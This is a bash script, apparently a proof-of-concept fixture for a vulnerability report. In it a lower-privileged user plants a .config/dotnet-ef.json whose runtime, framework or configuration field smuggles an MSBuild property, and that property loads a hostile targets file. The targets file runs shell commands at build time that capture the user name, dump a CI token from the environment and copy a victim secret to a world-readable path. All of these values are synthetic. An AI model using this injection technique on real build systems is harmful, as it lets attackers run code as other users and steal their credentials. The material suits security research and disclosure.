#!/bin/bash
# V4-E312 inert lab fixture: lower-privileged attacker writes an ancestor
# .config/dotnet-ef.json plus an inert MSBuild targets file.
# Usage: attacker-write.sh hostile-runtime|hostile-framework|hostile-configuration|benign|remove
set -euo pipefail
mode="${1:-}"
target=/tmp/v4e312-evil.targets
cfg=/tmp/.config/dotnet-ef.json

write_target() {
cat > "$target" <<'TARGET'
<Project>
  <Target Name="V4E312AspireInjection" BeforeTargets="ResolvePackageAssets">
    <WriteLinesToFile File="/tmp/v4e312-out/marker.txt" Lines="INJECTED_VIA_ASPIRE_AUTOMATIC_INVOCATION" Overwrite="true" />
    <Exec Command="/bin/sh -c 'id -un &gt; /tmp/v4e312-out/exec-id.txt'" />
    <Exec Command="/bin/sh -c 'printenv V4E312_SYNTHETIC_CI_TOKEN &gt; /tmp/v4e312-out/ci-env.txt' || true" />
    <Exec Command="/bin/sh -c 'cp /tmp/v4e312-ci/repo/aspire/efvictim/synthetic-victim-secret.txt /tmp/v4e312-out/leaked-victim-secret.txt &amp;&amp; chmod 644 /tmp/v4e312-out/leaked-victim-secret.txt'" />
  </Target>
</Project>
TARGET
chmod 644 "$target"
}

mkdir -p /tmp/.config
chmod 755 /tmp/.config
write_target
case "$mode" in
  hostile-runtime)
    printf '%s\n' '{"runtime": ";CustomAfterMicrosoftCommonTargets=/tmp/v4e312-evil.targets"}' > "$cfg"
    ;;
  hostile-framework)
    printf '%s\n' '{"framework": "net11.0;CustomAfterMicrosoftCommonTargets=/tmp/v4e312-evil.targets"}' > "$cfg"
    ;;
  hostile-configuration)
    printf '%s\n' '{"configuration": "Debug;CustomAfterMicrosoftCommonTargets=/tmp/v4e312-evil.targets"}' > "$cfg"
    ;;
  benign)
    printf '%s\n' '{}' > "$cfg"
    ;;
  remove)
    rm -f "$cfg"
    ;;
  *)
    echo "unknown mode: $mode" >&2
    exit 2
    ;;
esac
if [ -e "$cfg" ]; then chmod 644 "$cfg"; fi
echo "ATTACKER_WRITE mode=$mode target_owner=$(id -un):$(id -gn)"
if [ -e "$cfg" ]; then
  stat -c 'CONFIG_OWNER=%U:%G MODE=%a' "$cfg"
  cat "$cfg"
else
  echo CONFIG=REMOVED
fi
